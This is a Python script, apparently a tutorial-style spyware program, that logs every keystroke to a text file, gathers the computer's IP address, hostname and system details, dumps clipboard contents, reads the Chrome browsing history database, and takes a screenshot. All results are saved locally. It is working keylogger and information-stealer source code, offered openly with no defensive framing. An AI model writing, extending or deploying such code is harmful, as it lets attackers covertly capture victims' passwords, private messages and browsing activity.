from pynput.keyboard import Key, Listener  # recording keystrokes
import sqlite3  # get the data from a database
import datetime  # get the date
import socket  # get computer information
import platform  # get computer information
from requests import get  # get information from a website
import win32clipboard  # get clipboard information
from PIL import ImageGrab  # get screenshot
import pandas as pd  # manipulate with the acquired data

# ------------------------
# 1. RECORD KEYSTROKES
# ------------------------

log = ""  # store keystrokes as a string

# function to write the data to a text file
def write_file(data):
    with open("logs.txt", "w") as f:
        f.write(data)

# function to record the keystroke
def on_press(key):
    global log
    try:
        log += key.char  # get the character and add to log
    except AttributeError:
        if key == Key.space:
            log += ' '
        elif key == Key.enter:
            log += '\n'
        elif key == Key.tab:
            log += '\t'
        elif key == Key.backspace:
            log = log[:-1]
        else:
            log += f'[{key.name}]'  # optional: write special keys in brackets

    write_file(log)
    print(key)

# function to stop the recording
def on_release(key):
    if key == Key.esc:
        return False

# listener function
with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()


# -----------------------------------------------
# 2. GET COMPUTER INFO AND SAVE TO EXCEL FILE
# -----------------------------------------------

date = datetime.date.today()  # get the date

ip_address = socket.gethostbyname(socket.gethostname())  # IP address
processor = platform.processor()  # processor details
system = platform.system()  # OS
release = platform.release()
host_name = socket.gethostname()  # Host name

# create a DataFrame with computer information
data = {
    'Metric': ['Date', 'IP Address', 'Processor', 'System', 'Release', 'Host Name'],
    'Value': [date, ip_address, processor, system, release, host_name]
}
df = pd.DataFrame(data)

# save to Excel
df.to_excel('keystrokes.xlsx', index=False)

# -----------------------------------------------
# 3. GET CLIPBOARD INFO AND SAVE TO TEXT FILE
# -----------------------------------------------

def copy_clipboard():
    current_date = datetime.datetime.now()
    with open("clipboard.txt", "a") as f:
        try:
            win32clipboard.OpenClipboard()
            pasted_data = win32clipboard.GetClipboardData()
            win32clipboard.CloseClipboard()

            f.write("\n")
            f.write("Date and time: " + str(current_date) + "\n")
            f.write("Clipboard data:\n" + pasted_data + "\n")
        except:
            f.write("Failed to read clipboard data.\n")

copy_clipboard()

# -----------------------------------------------
# 4. GET GOOGLE CHROME HISTORY AND SAVE TO EXCEL
# -----------------------------------------------

# Replace 'username' with your actual username or dynamic path code
history_path = 'C:\\Users\\username\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\History'

try:
    conn = sqlite3.connect(history_path)
    cursor = conn.cursor()

    cursor.execute("""
        SELECT url, title, 
        datetime((last_visit_time/1000000)-11644473600, 'unixepoch', 'localtime') AS last_visit_time 
        FROM urls
    """)
    search_history = cursor.fetchall()

    df = pd.DataFrame(search_history, columns=['URL', 'Title', 'Timestamp'])
    df.to_excel("search_history.xlsx", index=False)

    conn.close()
except Exception as e:
    print("Error reading Chrome history:", e)

# -----------------------------------------------
# 5. TAKE A SCREENSHOT AND SAVE AS PNG
# -----------------------------------------------

def screenshot():
    im = ImageGrab.grab()
    im.save("screenshot.png")

screenshot()
